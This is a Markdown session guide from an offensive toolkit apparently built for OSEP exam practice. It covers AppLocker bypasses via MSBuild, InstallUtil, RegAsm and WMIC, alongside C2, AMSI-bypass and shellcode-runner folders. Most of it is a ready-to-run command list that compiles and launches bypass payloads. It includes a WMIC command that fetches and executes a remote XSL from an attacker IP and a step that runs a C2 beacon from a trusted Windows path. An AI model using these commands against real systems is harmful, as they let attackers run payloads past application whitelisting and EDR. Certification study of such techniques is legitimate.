# Session 5: AppLocker Bypass — Overview

## What We Built

| File | Bypass Method | Payload | Key Advantage |
|------|--------------|---------|--------------|
| `applocker_msbuild.csproj` | MSBuild inline C# | Cradle / Shellcode / Command | No DLL on disk, in-memory compile ⭐ |
| `applocker_installutil.cs` | InstallUtil DLL load | Cradle / Shellcode / CLM | Most reliable, well-tested |
| `applocker_regasm.cs` | RegAsm COM registration | Cradle | Less monitored by EDR |
| `applocker_wmic.xsl` | WMIC XSL stylesheet | Cradle | Remote exec possible (no file on target) |
| `applocker_guide.md` | Reference | All techniques + trusted paths | Comprehensive exam reference |

## Quick Command Reference

```cmd
:: MSBuild (BEST — no compilation)
MSBuild.exe bypass.csproj

:: InstallUtil
csc.exe /target:library /platform:x64 /unsafe /out:b.dll applocker_installutil.cs
InstallUtil.exe /logfile= /LogToConsole=false /U b.dll

:: RegAsm
sn.exe -k key.snk
csc.exe /target:library /platform:x64 /keyfile:key.snk /out:b.dll applocker_regasm.cs
RegAsm.exe /U b.dll

:: WMIC (remote — no file on target!)
wmic os get /format:"http://192.168.45.175/bypass.xsl"

:: Trusted path (simplest)
copy beacon.exe C:\Windows\Tasks\update.exe && C:\Windows\Tasks\update.exe
```

## Toolkit Structure After Session 5

```
osep_toolkit/
├── adaptix_c2/                    ← Session 1
├── amsi_bypasses/                 ← Pre-built
├── shellcode_runners/             ← Session 2
├── powershell_runners/            ← Session 3
├── vba_macros/                    ← Session 4
├── applocker_bypass/              ← NEW (Session 5)
│   ├── applocker_msbuild.csproj   ← MSBuild inline C# ⭐
│   ├── applocker_installutil.cs   ← InstallUtil multi-mode
│   ├── applocker_regasm.cs        ← RegAsm/RegSvcs
│   ├── applocker_wmic.xsl         ← WMIC XSL
│   ├── applocker_guide.md         ← Comprehensive reference
│   └── SESSION5_GUIDE.md          ← This file
└── MASTER_PROMPT_FOR_NEW_CHAT.md
```
